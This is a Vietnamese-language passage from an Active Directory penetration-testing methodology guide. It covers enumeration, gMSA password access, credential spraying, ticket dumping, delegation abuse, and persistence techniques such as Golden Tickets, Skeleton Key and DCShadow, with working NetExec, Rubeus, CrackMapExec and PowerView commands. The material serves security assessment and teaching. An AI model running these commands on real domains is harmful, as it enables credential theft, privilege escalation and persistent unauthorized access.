  Rất dễ lấy được toàn bộ tên người dùng trong miền từ Windows (`net user /domain` ,`Get-DomainUser` hoặc `wmic useraccount get name,sid`). Trên Linux, bạn có thể dùng: `GetADUsers.py -all -dc-ip 10.10.10.110 domain.com/username` hoặc `enum4linux -a -u "user" -p "password" <DC IP>`

> Dù phần Liệt kê này có vẻ ngắn, đây là phần quan trọng nhất. Truy cập các liên kết (đặc biệt là những liên kết về cmd, powershell, powerview và BloodHound), tìm hiểu cách liệt kê một miền và thực hành cho đến khi bạn thấy thành thạo. Trong một đợt đánh giá, đây sẽ là thời điểm then chốt để tìm đường đạt DA hoặc quyết định rằng không thể làm gì thêm.

### <span class="translation-source-anchor" id="predictable-pre-created-computer-accounts---gmsa-password-access"></span>Tài khoản máy tính được tạo sẵn có thể đoán được -> quyền truy cập mật khẩu gMSA

Các tài khoản máy tính được chuẩn bị cho việc tham gia miền kiểu cũ có thể giữ lại mật khẩu ban đầu dễ đoán. Mô-đun `pre2k` của NetExec xác định giá trị `userAccountControl` đặc trưng là `4128` (`WORKSTATION_TRUST_ACCOUNT | PASSWD_NOTREQD`) và thử lấy Kerberos TGT bằng 14 ký tự đầu của tên máy tính viết thường, bỏ ký tự `$` ở cuối. Hãy coi giá trị UAC này là bộ lọc để chọn các ứng viên, thay vì cho rằng chỉ riêng việc thuộc **Pre-Windows 2000 Compatible Access** đã chứng minh mật khẩu yếu.<sup>[[18]](#references)[[20]](#references)</sup>

Dùng phương pháp liệt kê LDAP đã xác thực để kiểm tra các ứng viên và lưu những TGT thành công. `ALL=True` mở rộng phạm vi kiểm tra vượt ra ngoài các đối tượng khớp bộ lọc mặc định `4128`.<sup>[[18]](#references)</sup>

```bash
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k -o ALL=True

# Validate a candidate explicitly with Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k
```

Bind mặc định/NTLM thất bại **không** làm mất giá trị của phát hiện này: hãy thử với `-k`, một FQDN phân giải thành DC và đồng hồ được đồng bộ với KDC. Những lần chạy mô-đun thành công sẽ ghi danh sách ứng viên và các ccache thu được vào `~/.nxc/modules/pre2k/`.<sup>[[18]](#references)[[20]](#references)</sup>

Sau khi xâm nhập principal máy tính, hãy lập sơ đồ các nhóm lồng nhau mà principal này thuộc về và các quyền kiểm soát hướng ra ngoài. Cụ thể, các principal được nêu trong bộ mô tả bảo mật `msDS-GroupMSAMembership` của một gMSA có thể đọc `msDS-ManagedPassword`; Kết quả `--gmsa` của NetExec hiển thị các principal được phép và trả về hàm băm NT hiện tại khi máy tính dùng để xác thực được cấp quyền.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Enumerate gMSAs and their password readers with the initial user
netexec ldap dc.corp.local -u auditor -p 'Password!' --gmsa

# Re-query as the compromised computer through Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k --gmsa
```

Sau đó, hãy đánh giá gMSA thu được như mọi thông tin xác thực khác: kiểm tra tư cách thành viên nhóm cục bộ/miền, quyền đăng nhập, SPN, ủy quyền và các dịch vụ có thể truy cập trước khi thử pass-the-hash. Đường truy xuất dựa trên ACL này khác với [Golden gMSA/dMSA](golden-dmsa-gmsa.md), vốn suy ra mật khẩu được quản lý sau khi khóa gốc KDS bị xâm phạm.<sup>[[20]](#references)</sup>

Principal máy tính cũng có thể kiểm soát hướng ra ngoài đối với các đối tượng máy tính hoặc nhóm khác. Sau khi có được một principal, hãy kiểm tra riêng các nhóm lồng nhau mà nó thuộc về và ACL hiệu lực: quyền ghi trên một đối tượng máy tính khác có thể cho phép thay đổi tài khoản, còn quyền thành viên nhóm có thể dẫn đến vai trò đăng nhập. Chỉ riêng cờ tài khoản được dàn dựng, quy ước đặt tên dễ đoán hoặc cạnh `GenericWrite` không chứng minh được toàn bộ đường tấn công.

Một bản sao có thể đọc được của blob `msDS-ManagedPassword` trong tệp, thư mục chia sẻ hoặc bản sao lưu là một đường lộ lọt riêng: ACL quyền đọc LDAP không thể bảo vệ bản sao được lưu ở nơi khác. Hãy xác thực rằng dữ liệu là blob mật khẩu được quản lý trước khi diễn giải, đồng thời phân biệt trường hợp này với cả quyền đọc LDAP được cấp phép lẫn việc suy ra từ khóa gốc KDS.

### Kerberoast

Kerberoasting là quá trình lấy **vé TGS** mà các dịch vụ gắn với tài khoản người dùng sử dụng, rồi bẻ khóa chúng — khóa mã hóa dựa trên mật khẩu người dùng — theo phương thức **ngoại tuyến**.

Tìm hiểu thêm về nội dung này tại:


{{#ref}}
kerberoast.md
{{#endref}}

### <span class="translation-source-anchor" id="remote-connection-rdp-ssh-ftp-win-rm-etc"></span>Kết nối từ xa (RDP, SSH, FTP, Win-RM, v.v.)

Sau khi lấy được một số thông tin xác thực, bạn có thể kiểm tra xem mình có quyền truy cập vào **máy** nào không. Bạn có thể dùng **CrackMapExec** để thử kết nối đến nhiều máy chủ bằng các giao thức khác nhau, dựa trên kết quả quét cổng của mình.

### <span class="translation-source-anchor" id="local-privilege-escalation"></span>Leo thang đặc quyền cục bộ

Nếu bạn đã xâm nhập được thông tin xác thực hoặc phiên của một người dùng miền thông thường và có thể truy cập **bất kỳ máy nào trong miền**, hãy tìm đường **leo thang đặc quyền cục bộ và thu thập thông tin xác thực**. Quyền quản trị viên cục bộ có thể cho phép bạn **trích xuất hàm băm của người dùng khác** từ bộ nhớ (LSASS) và bộ nhớ cục bộ (SAM).

Cuốn sách này có một trang đầy đủ về [**leo thang đặc quyền cục bộ trên Windows**](../windows-local-privilege-escalation/index.html) cùng một [**danh sách kiểm tra**](../checklist-windows-privilege-escalation.md). Ngoài ra, đừng quên sử dụng [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite).

### <span class="translation-source-anchor" id="current-session-tickets"></span>Vé phiên hiện tại

**Không có khả năng** bạn sẽ tìm thấy **vé** trong phiên người dùng hiện tại **cho phép bạn truy cập** vào các tài nguyên bất ngờ, nhưng bạn có thể kiểm tra:

```bash
## List all tickets (if not admin, only current user tickets)
.\Rubeus.exe triage
## Dump the interesting one by luid
.\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
[IO.File]::WriteAllBytes("ticket.kirbi", [Convert]::FromBase64String("<BASE64_TICKET>"))
```

### <span class="translation-source-anchor" id="ntlm-relay-1"></span>Chuyển tiếp NTLM

Khi có thông tin xác thực miền hoặc phiên người dùng, hãy xem lại các [**cuộc tấn công chuyển tiếp**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) NTLM: các kỹ thuật liệt kê có xác thực và ép buộc có thể làm lộ những đường chuyển tiếp vốn không khả dụng trong quá trình trinh sát chưa xác thực.

### <span class="translation-source-anchor" id="looks-for-creds-in-computer-shares--smb-shares"></span>Tìm thông tin xác thực trong các thư mục chia sẻ trên máy tính | Thư mục chia sẻ SMB

Giờ đây khi đã có một số thông tin xác thực cơ bản, bạn nên kiểm tra xem mình có thể **tìm** thấy **tệp thú vị nào đang được chia sẻ trong AD** không. Bạn có thể làm việc này thủ công, nhưng đây là công việc lặp đi lặp lại rất nhàm chán (nhất là khi tìm thấy hàng trăm tài liệu cần kiểm tra).

[**Truy cập liên kết này để tìm hiểu về các công cụ bạn có thể sử dụng.**](../../network-services-pentesting/pentesting-smb/index.html#domain-shared-folders-search)

### <span class="translation-source-anchor" id="steal-ntlm-creds-1"></span>Đánh cắp thông tin xác thực NTLM

Nếu có thể **truy cập các máy tính hoặc thư mục chia sẻ khác** , bạn có thể **đặt các tệp** (chẳng hạn như tệp SCF) mà khi được truy cập bằng cách nào đó sẽ k**ích hoạt quá trình xác thực NTLM đến máy của bạn** , nhờ đó bạn có thể **đánh cắp** **thử thách NTLM** để bẻ khóa:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="cve-2021-1675cve-2021-34527-printnightmare"></span>CVE-2021-1675/CVE-2021-34527 Ác mộng in ấn

Lỗ hổng này cho phép bất kỳ người dùng nào đã xác thực **xâm nhập bộ điều khiển miền**.


{{#ref}}
printnightmare.md
{{#endref}}

## <span class="translation-source-anchor" id="privilege-escalation-on-active-directory-with-privileged-credentialssession"></span>Leo thang đặc quyền trên Active Directory KHI CÓ thông tin xác thực/phiên đặc quyền

**Đối với các kỹ thuật sau, tài khoản người dùng miền thông thường là chưa đủ; bạn cần một số đặc quyền/thông tin xác thực đặc biệt để thực hiện các cuộc tấn công này.**

### <span class="translation-source-anchor" id="hash-extraction"></span>Trích xuất hàm băm

Hy vọng bạn đã **xâm nhập được một tài khoản quản trị cục bộ** bằng cách sử dụng [AsRepRoast](asreproast.md), [Password Spraying](password-spraying.md), [Kerberoast](kerberoast.md), [Responder](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md), bao gồm cả chuyển tiếp, [EvilSSDP](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md), [leo thang đặc quyền cục bộ](../windows-local-privilege-escalation/index.html).\
Sau đó, đã đến lúc trích xuất tất cả hàm băm trong bộ nhớ và trên máy.\
[**Đọc trang này để tìm hiểu các cách khác nhau lấy hàm băm.**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

### <span class="translation-source-anchor" id="pass-the-hash"></span>Tấn công chuyển tiếp giá trị băm

**Khi đã có hàm băm của người dùng**, bạn có thể dùng nó để **mạo danh** người dùng đó.\
Bạn cần sử dụng một **công cụ** để **thực hiện** **xác thực NTLM bằng** **hàm băm** đó, **hoặc** bạn có thể tạo một **sessionlogon** mới và **tiêm** **hàm băm** đó vào **LSASS**, để mỗi khi **thực hiện xác thực NTLM**, **hàm băm đó sẽ được sử dụng.** Đây là cách mà mimikatz thực hiện.\
[**Đọc trang này để biết thêm thông tin.**](../ntlm/index.html#pass-the-hash)

### <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>Về Pass the Hash/Pass the Key

Cuộc tấn công này nhằm **dùng hàm băm NTLM của người dùng để yêu cầu vé Kerberos**, thay cho cách Pass The Hash phổ biến qua giao thức NTLM. Vì vậy, cách này có thể đặc biệt **hữu ích trong các mạng đã tắt giao thức NTLM** và chỉ cho phép **Kerberos** làm giao thức xác thực.


{{#ref}}
over-pass-the-hash-pass-the-key.md
{{#endref}}

### <span class="translation-source-anchor" id="pass-the-ticket"></span>Chuyển vé

Trong phương thức tấn công **Pass The Ticket (PTT)** , kẻ tấn công **đánh cắp vé xác thực của người dùng** thay vì mật khẩu hoặc giá trị hàm băm của họ. Sau đó, vé bị đánh cắp này được dùng để **mạo danh người dùng**, qua đó giành quyền truy cập trái phép vào các tài nguyên và dịch vụ trong mạng.


{{#ref}}
pass-the-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="credentials-reuse"></span>Tái sử dụng thông tin xác thực

Nếu bạn có **hàm băm** hoặc **mật khẩu** của một **quản trị viên cục bộ**, bạn nên thử **đăng nhập cục bộ** vào các **máy tính** khác bằng thông tin đó.

```bash
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

> [!WARNING]
> Lưu ý rằng cách này khá **dễ bị phát hiện** và **LAPS** có thể **giảm thiểu** rủi ro.

### <span class="translation-source-anchor" id="mssql-abuse--trusted-links"></span>Lạm dụng MSSQL và các liên kết đáng tin cậy

Nếu người dùng có quyền **truy cập các phiên bản MSSQL**, họ có thể dùng chúng để **thực thi lệnh** trên máy chủ MSSQL (nếu chạy bằng tài khoản SA), **đánh cắp** **hàm băm** NetNTLM hoặc thậm chí thực hiện một **cuộc tấn công** **chuyển tiếp**.\
Nếu một phiên bản MSSQL được phiên bản khác tin cậy thông qua liên kết cơ sở dữ liệu, người dùng có quyền trên cơ sở dữ liệu được liên kết có thể **lợi dụng mối quan hệ tin cậy để thực thi truy vấn trên phiên bản kia**. Các mối quan hệ tin cậy này có thể được liên kết với nhau và cuối cùng dẫn đến một cơ sở dữ liệu cấu hình sai, nơi người dùng có thể thực thi lệnh.\
**Các liên kết giữa các cơ sở dữ liệu vẫn hoạt động ngay cả qua các mối quan hệ tin cậy giữa các forest.**


{{#ref}}
abusing-ad-mssql.md
{{#endref}}

### <span class="translation-source-anchor" id="it-assetdeployment-platforms-abuse"></span>Lạm dụng nền tảng quản lý tài sản/triển khai CNTT

Các bộ công cụ kiểm kê và triển khai của bên thứ ba thường mở ra những đường dẫn mạnh mẽ để truy cập thông tin xác thực và thực thi mã. Xem:

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

{{#ref}}
lansweeper-security.md
{{#endref}}

### <span class="translation-source-anchor" id="unconstrained-delegation"></span>Ủy quyền không giới hạn

Nếu bạn tìm thấy bất kỳ đối tượng Máy tính nào có thuộc tính [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) và bạn có đặc quyền miền trên máy tính đó, bạn sẽ có thể trích xuất TGT từ bộ nhớ của mọi người dùng đăng nhập vào máy tính đó.\
Vì vậy, nếu **Quản trị viên miền đăng nhập vào máy tính**, bạn sẽ có thể trích xuất TGT của họ và mạo danh họ bằng [Pass the Ticket](pass-the-ticket.md).\
Nhờ ủy quyền có giới hạn, thậm chí bạn có thể **tự động xâm phạm Máy chủ In** (hy vọng đó sẽ là một DC).


{{#ref}}
unconstrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="constrained-delegation"></span>Ủy quyền bị giới hạn

Nếu một người dùng hoặc máy tính được phép sử dụng “Ủy quyền có giới hạn”, thì đối tượng đó có thể **mạo danh bất kỳ người dùng nào để truy cập một số dịch vụ trên máy tính**.\
Sau đó, nếu bạn **xâm phạm hàm băm** của người dùng/máy tính này, bạn sẽ có thể **mạo danh bất kỳ người dùng nào** (kể cả quản trị viên miền) để truy cập một số dịch vụ.


{{#ref}}
constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="resourced-based-constrain-delegation"></span>Ủy quyền có giới hạn dựa trên tài nguyên

Có đặc quyền **WRITE** trên một đối tượng Active Directory của máy tính từ xa cho phép thực thi mã với **đặc quyền nâng cao**:


{{#ref}}
resource-based-constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="permissionsacls-abuse"></span>Lạm dụng quyền/ACL

Người dùng bị xâm phạm có thể có một số **đặc quyền đáng chú ý đối với một số đối tượng miền** , giúp bạn **di chuyển** ngang và/**nâng cấp** đặc quyền.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="printer-spooler-service-abuse"></span>Lạm dụng dịch vụ Bộ đệm In

Phát hiện dịch vụ **Spool đang lắng nghe** trong miền có thể bị **lạm dụng** để **thu thập thông tin xác thực mới** và **nâng cấp đặc quyền**.


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="third-party-sessions-abuse"></span>Lạm dụng phiên của bên thứ ba

Nếu **những người dùng khác** **truy cập** vào máy đã bị **xâm phạm** , bạn có thể **thu thập thông tin xác thực từ bộ nhớ** và thậm chí **chèn beacon vào các tiến trình của họ** để mạo danh họ.\
Thông thường người dùng sẽ truy cập hệ thống qua RDP, vì vậy dưới đây là cách thực hiện một vài cuộc tấn công nhằm vào các phiên RDP của bên thứ ba:


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### LAPS

**LAPS** cung cấp hệ thống quản lý **mật khẩu Quản trị viên cục bộ** trên các máy tính đã tham gia miền, bảo đảm mật khẩu được **tạo ngẫu nhiên**, là duy nhất và thường xuyên được **thay đổi**. Các mật khẩu này được lưu trữ trong Active Directory và quyền truy cập được kiểm soát bằng ACL, chỉ dành cho người dùng được ủy quyền. Khi có đủ quyền truy cập các mật khẩu này, bạn có thể chuyển hướng sang các máy tính khác.


{{#ref}}
laps.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-theft"></span>Đánh cắp chứng chỉ

Để tìm hiểu về đăng ký AD CS, ánh xạ chứng chỉ và liệt kê trước khi tiến hành đánh cắp chứng chỉ hoặc lạm dụng mẫu, hãy xem [Tổng quan về chứng chỉ AD](ad-certificates.md).

**Thu thập chứng chỉ** từ máy bị xâm phạm có thể là một cách để leo thang đặc quyền trong môi trường:


{{#ref}}
ad-certificates/certificate-theft.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-templates-abuse"></span>Lạm dụng mẫu chứng chỉ

Nếu được cấu hình các **mẫu dễ bị tấn công** , bạn có thể lạm dụng chúng để leo thang đặc quyền:


{{#ref}}
ad-certificates/domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="post-exploitation-with-high-privilege-account"></span>Hậu khai thác bằng tài khoản có đặc quyền cao

### <span class="translation-source-anchor" id="dumping-domain-credentials"></span>Trích xuất thông tin xác thực miền

Sau khi có đặc quyền **Quản trị viên miền** , hoặc tốt hơn nữa là **Quản trị viên doanh nghiệp** , bạn có thể **trích xuất** **cơ sở dữ liệu miền**: _ntds.dit_.

[**Xem thông tin chi tiết về cuộc tấn công DCSync tại đây**](dcsync.md).

[**Xem thông tin chi tiết về cách đánh cắp NTDS.dit tại đây**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

Kho lưu trữ bản sao lưu có thể đọc được, chứa `ntds.dit` cùng với hive `SYSTEM`, cần được xem là dữ liệu thư mục đã bị lộ ngay cả trước khi giải nén. Một hàm băm mật khẩu đã cũ không có nghĩa là các thuộc tính khác của đối tượng an toàn: những trường như `description` có thể chứa thông tin xác thực hoặc ghi chú vận hành. Trước tiên, hãy kiểm tra tên các mục trong kho lưu trữ và không đưa nội dung cơ sở dữ liệu đã giải nén vào đầu ra liệt kê thông thường.

### <span class="translation-source-anchor" id="privesc-as-persistence"></span>Leo thang đặc quyền để duy trì quyền truy cập

Một số kỹ thuật đã thảo luận trước đó có thể được dùng để duy trì quyền truy cập.\
Ví dụ, bạn có thể:

- Khiến người dùng dễ bị tấn công bằng [**Kerberoast**](kerberoast.md)

  ```bash
  Set-DomainObject -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}r
  ```

- Khiến người dùng dễ bị tấn công bằng [**ASREPRoast**](asreproast.md)

  ```bash
  Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
  ```

- Cấp cho người dùng quyền [**DCSync**](#dcsync)

  ```bash
  Add-DomainObjectAcl -TargetIdentity "DC=SUB,DC=DOMAIN,DC=LOCAL" -PrincipalIdentity bfarmer -Rights DCSync
  ```

### <span class="translation-source-anchor" id="silver-ticket"></span>Vé bạc

**Cuộc tấn công Silver Ticket** tạo một **vé Dịch vụ cấp vé (TGS) hợp lệ** cho một dịch vụ cụ thể bằng cách sử dụng **hàm băm NTLM** (chẳng hạn như **hàm băm của tài khoản PC**). Phương pháp này được sử dụng để **truy cập các đặc quyền của dịch vụ**.


{{#ref}}
silver-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="golden-ticket"></span>Vé vàng

**Cuộc tấn công Golden Ticket** là khi kẻ tấn công giành được quyền truy cập vào **hàm băm NTLM của tài khoản krbtgt** trong môi trường Active Directory (AD). Tài khoản này đặc biệt vì nó được dùng để ký tất cả **Vé cấp vé (TGT)**, vốn thiết yếu cho việc xác thực trong mạng AD.

Khi kẻ tấn công lấy được hàm băm này, chúng có thể tạo **TGT** cho bất kỳ tài khoản nào chúng chọn (tấn công Silver Ticket).


{{#ref}}
golden-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="diamond-ticket"></span>Vé Diamond

Các vé này tương tự Golden Ticket, nhưng được tạo giả theo cách **qua mặt các cơ chế phát hiện Golden Ticket phổ biến.**


{{#ref}}
diamond-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-account-persistence"></span>**Duy trì quyền truy cập tài khoản bằng chứng chỉ**

**Sở hữu chứng chỉ của một tài khoản hoặc có thể yêu cầu cấp chứng chỉ** là một cách rất hiệu quả để duy trì quyền truy cập vào tài khoản người dùng (ngay cả khi người dùng đổi mật khẩu):


{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-domain-persistence"></span>**Duy trì quyền truy cập vào miền bằng chứng chỉ**

**Cũng có thể dùng chứng chỉ để duy trì quyền truy cập với đặc quyền cao trong miền:**


{{#ref}}
ad-certificates/domain-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="adminsdholder-group"></span>Nhóm AdminSDHolder

Đối tượng **AdminSDHolder** trong Active Directory bảo đảm an toàn cho các **nhóm đặc quyền** (như Domain Admins và Enterprise Admins) bằng cách áp dụng một **danh sách kiểm soát truy cập (ACL)** tiêu chuẩn cho các nhóm này, nhằm ngăn chặn những thay đổi trái phép. Tuy nhiên, tính năng này có thể bị khai thác; nếu kẻ tấn công sửa đổi ACL của AdminSDHolder để cấp toàn quyền truy cập cho một người dùng thông thường, người dùng đó sẽ giành được quyền kiểm soát rộng rãi đối với tất cả các nhóm đặc quyền. Vì vậy, biện pháp bảo mật vốn nhằm bảo vệ này có thể phản tác dụng, cho phép truy cập trái phép nếu không được giám sát chặt chẽ.

[**Tìm hiểu thêm về nhóm AdminDSHolder tại đây.**](privileged-groups-and-token-privileges.md#adminsdholder-group)

### <span class="translation-source-anchor" id="dsrm-credentials"></span>Thông tin xác thực DSRM

Trong mỗi **bộ điều khiển miền (DC)** đều có một tài khoản **quản trị viên cục bộ** . Sau khi có được quyền quản trị trên máy đó, có thể trích xuất hàm băm của tài khoản Administrator cục bộ bằng **mimikatz**. Tiếp theo, cần sửa đổi sổ đăng ký để **bật việc sử dụng mật khẩu này**, qua đó cho phép truy cập từ xa vào tài khoản Administrator cục bộ.


{{#ref}}
dsrm-credentials.md
{{#endref}}

### <span class="translation-source-anchor" id="acl-persistence"></span>Duy trì quyền truy cập qua ACL

Bạn có thể **cấp** một số **quyền đặc biệt** cho một **người dùng** trên một số đối tượng miền cụ thể, cho phép người dùng đó **leo thang đặc quyền trong tương lai**.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="security-descriptors"></span>Bộ mô tả bảo mật

**Bộ mô tả bảo mật** được dùng để **lưu trữ** các **quyền** mà một **đối tượng** có **đối với** một **đối tượng**. Chỉ cần **thực hiện** một **thay đổi nhỏ** trong **bộ mô tả bảo mật** của một đối tượng là bạn có thể giành được các đặc quyền rất đáng kể trên đối tượng đó mà không cần thuộc một nhóm đặc quyền.


{{#ref}}
security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="dynamic-objects-anti-forensics--evasion"></span>Đối tượng động để chống pháp chứng / né tránh phát hiện

Lạm dụng lớp phụ trợ `dynamicObject` để tạo các đối tượng chính/GPO/bản ghi DNS tồn tại trong thời gian ngắn bằng `entryTTL`/`msDS-Entry-Time-To-Die`; chúng tự xóa mà không để lại tombstone, xóa dấu vết LDAP nhưng vẫn để lại các SID mồ côi, các tham chiếu `gPLink` bị hỏng hoặc phản hồi DNS được lưu trong bộ nhớ đệm (ví dụ: làm nhiễm bẩn ACE của AdminSDHolder hoặc chuyển hướng `gPCFileSysPath`/DNS tích hợp với AD độc hại).

{{#ref}}
ad-dynamic-objects-anti-forensics.md
{{#endref}}

### <span class="translation-source-anchor" id="skeleton-key"></span>Chìa khóa vạn năng

Thay đổi **LSASS** trong bộ nhớ để thiết lập **mật khẩu dùng chung**, cấp quyền truy cập vào mọi tài khoản trong miền.


{{#ref}}
skeleton-key.md
{{#endref}}

### <span class="translation-source-anchor" id="custom-ssp"></span>SSP tùy chỉnh

[Tìm hiểu SSP (Nhà cung cấp hỗ trợ bảo mật) là gì tại đây.](../authentication-credentials-uac-and-efs/index.html#security-support-provider-interface-sspi)\
Bạn có thể tạo **SSP của riêng mình** để **thu thập** **văn bản thuần** chứa **thông tin xác thực** được dùng để truy cập máy.


{{#ref}}
custom-ssp.md
{{#endref}}

### DCShadow

Nó đăng ký một **Bộ điều khiển miền mới** trong AD và dùng nó để **đẩy các thuộc tính** (SIDHistory, SPN...) lên các đối tượng được chỉ định **mà không** để lại bất kỳ **nhật ký** nào về các **thay đổi**. Bạn **cần quyền DA** và phải ở trong **miền gốc**.\
Lưu ý rằng nếu bạn dùng dữ liệu sai, nhật ký sẽ trông khá khó coi.


{{#ref}}
dcshadow.md
{{#endref}}

### <span class="translation-source-anchor" id="laps-persistence"></span>Duy trì quyền truy cập bằng LAPS

Trước đây, chúng ta đã thảo luận về cách nâng cao đặc quyền nếu bạn có **đủ quyền để đọc mật khẩu LAPS**. Tuy nhiên, những mật khẩu này cũng có thể được dùng để **duy trì quyền truy cập**.\
Kiểm tra:


{{#ref}}
laps.md
{{#endref}}

## <span class="translation-source-anchor" id="forest-privilege-escalation---domain-trusts"></span>Nâng cao đặc quyền trong rừng - Quan hệ tin cậy giữa các miền

Microsoft xem **rừng** là ranh giới bảo mật. Điều này có nghĩa là **việc xâm nhập một miền có thể dẫn đến nguy cơ toàn bộ rừng bị xâm nhập**.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="basic-information"></span>Thông tin cơ bản

[**Quan hệ tin cậy giữa các miền**](<http://technet.microsoft.com/en-us/library/cc759554(v=ws.10).aspx>) là một cơ chế bảo mật cho phép người dùng từ **miền** này truy cập tài nguyên trong **miền** khác. Về cơ bản, cơ chế này tạo liên kết giữa các hệ thống xác thực của hai miền, cho phép quá trình xác minh xác thực diễn ra liền mạch. Khi thiết lập quan hệ tin cậy, các miền trao đổi và lưu giữ những **khóa** cụ thể trong **Bộ điều khiển miền (DC)** của mình; các khóa này rất quan trọng đối với tính toàn vẹn của quan hệ tin cậy.

Trong tình huống thông thường, nếu người dùng muốn truy cập dịch vụ trong một **miền được tin cậy**, trước tiên họ phải yêu cầu một vé đặc biệt gọi là **vé TGT liên miền** từ DC của miền mình. TGT này được mã hóa bằng một **khóa** dùng chung mà cả hai miền đã thống nhất. Sau đó, người dùng xuất trình TGT này cho **DC của miền được tin cậy** để nhận vé dịch vụ (**TGS**). Sau khi DC của miền được tin cậy xác thực thành công TGT liên miền, DC sẽ cấp TGS, cho phép người dùng truy cập dịch vụ.

**Các bước**:

1. **Máy khách** trong **Miền 1** bắt đầu quy trình bằng cách dùng **mã băm NTLM** để yêu cầu **Vé cấp vé (TGT)** từ **Bộ điều khiển miền (DC1)**.
2. DC1 cấp TGT mới nếu máy khách được xác thực thành công.
3. Sau đó, máy khách yêu cầu DC1 cấp một **vé cấp vé liên miền (inter-realm TGT)** , cần thiết để truy cập tài nguyên trong **Miền 2**.
4. Vé cấp vé liên miền được mã hóa bằng **khóa tin cậy** dùng chung giữa DC1 và DC2 trong khuôn khổ mối quan hệ tin cậy miền hai chiều.
5. Máy khách gửi vé cấp vé liên miền đến **Bộ điều khiển miền của Miền 2 (DC2)**.
6. DC2 xác minh vé cấp vé liên miền bằng khóa tin cậy dùng chung và, nếu vé hợp lệ, cấp một **vé dịch vụ cấp vé (TGS)** cho máy chủ trong Miền 2 mà máy khách muốn truy cập.
7. Cuối cùng, máy khách trình vé TGS này cho máy chủ—vé được mã hóa bằng giá trị băm tài khoản của máy chủ—để truy cập dịch vụ trong Miền 2.

### <span class="translation-source-anchor" id="different-trusts"></span>Các loại mối quan hệ tin cậy khác nhau

Điều quan trọng cần lưu ý là **mối quan hệ tin cậy có thể là một chiều hoặc hai chiều**. Với tùy chọn hai chiều, cả hai miền đều tin cậy lẫn nhau; còn trong mối quan hệ tin cậy **một chiều** , một miền sẽ là miền **được tin cậy** , miền còn lại là miền **tin cậy** . Trong trường hợp sau, **bạn chỉ có thể truy cập tài nguyên trong miền tin cậy từ miền được tin cậy**.

Nếu Miền A tin cậy Miền B, A là miền tin cậy còn B là miền được tin cậy. Hơn nữa, trong **Miền A**, đây là mối quan hệ tin cậy **đi ra**; còn trong **Miền B**, đây là mối quan hệ tin cậy **đi vào**.

**Các kiểu quan hệ tin cậy khác nhau**

- **Mối quan hệ tin cậy cha-con**: Đây là cấu hình phổ biến trong cùng một rừng, trong đó miền con tự động có mối quan hệ tin cậy bắc cầu hai chiều với miền cha. Về cơ bản, điều này có nghĩa là các yêu cầu xác thực có thể luân chuyển liền mạch giữa miền cha và miền con.
- **Mối quan hệ tin cậy liên kết chéo**: Còn gọi là “mối quan hệ tin cậy lối tắt”, loại này được thiết lập giữa các miền con để đẩy nhanh quá trình chuyển tiếp. Trong các rừng phức tạp, các yêu cầu chuyển tiếp xác thực thường phải đi lên đến gốc rừng rồi mới đi xuống miền đích. Việc tạo liên kết chéo giúp rút ngắn hành trình này, đặc biệt hữu ích trong các môi trường phân bố rộng về mặt địa lý.
- **Mối quan hệ tin cậy bên ngoài**: Loại này được thiết lập giữa các miền khác nhau, không liên quan với nhau và vốn không có tính bắc cầu. Theo [tài liệu của Microsoft](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>), mối quan hệ tin cậy bên ngoài hữu ích khi cần truy cập tài nguyên trong một miền nằm ngoài rừng hiện tại và không được kết nối thông qua mối quan hệ tin cậy giữa các rừng. Lọc SID giúp tăng cường bảo mật cho các mối quan hệ tin cậy bên ngoài.
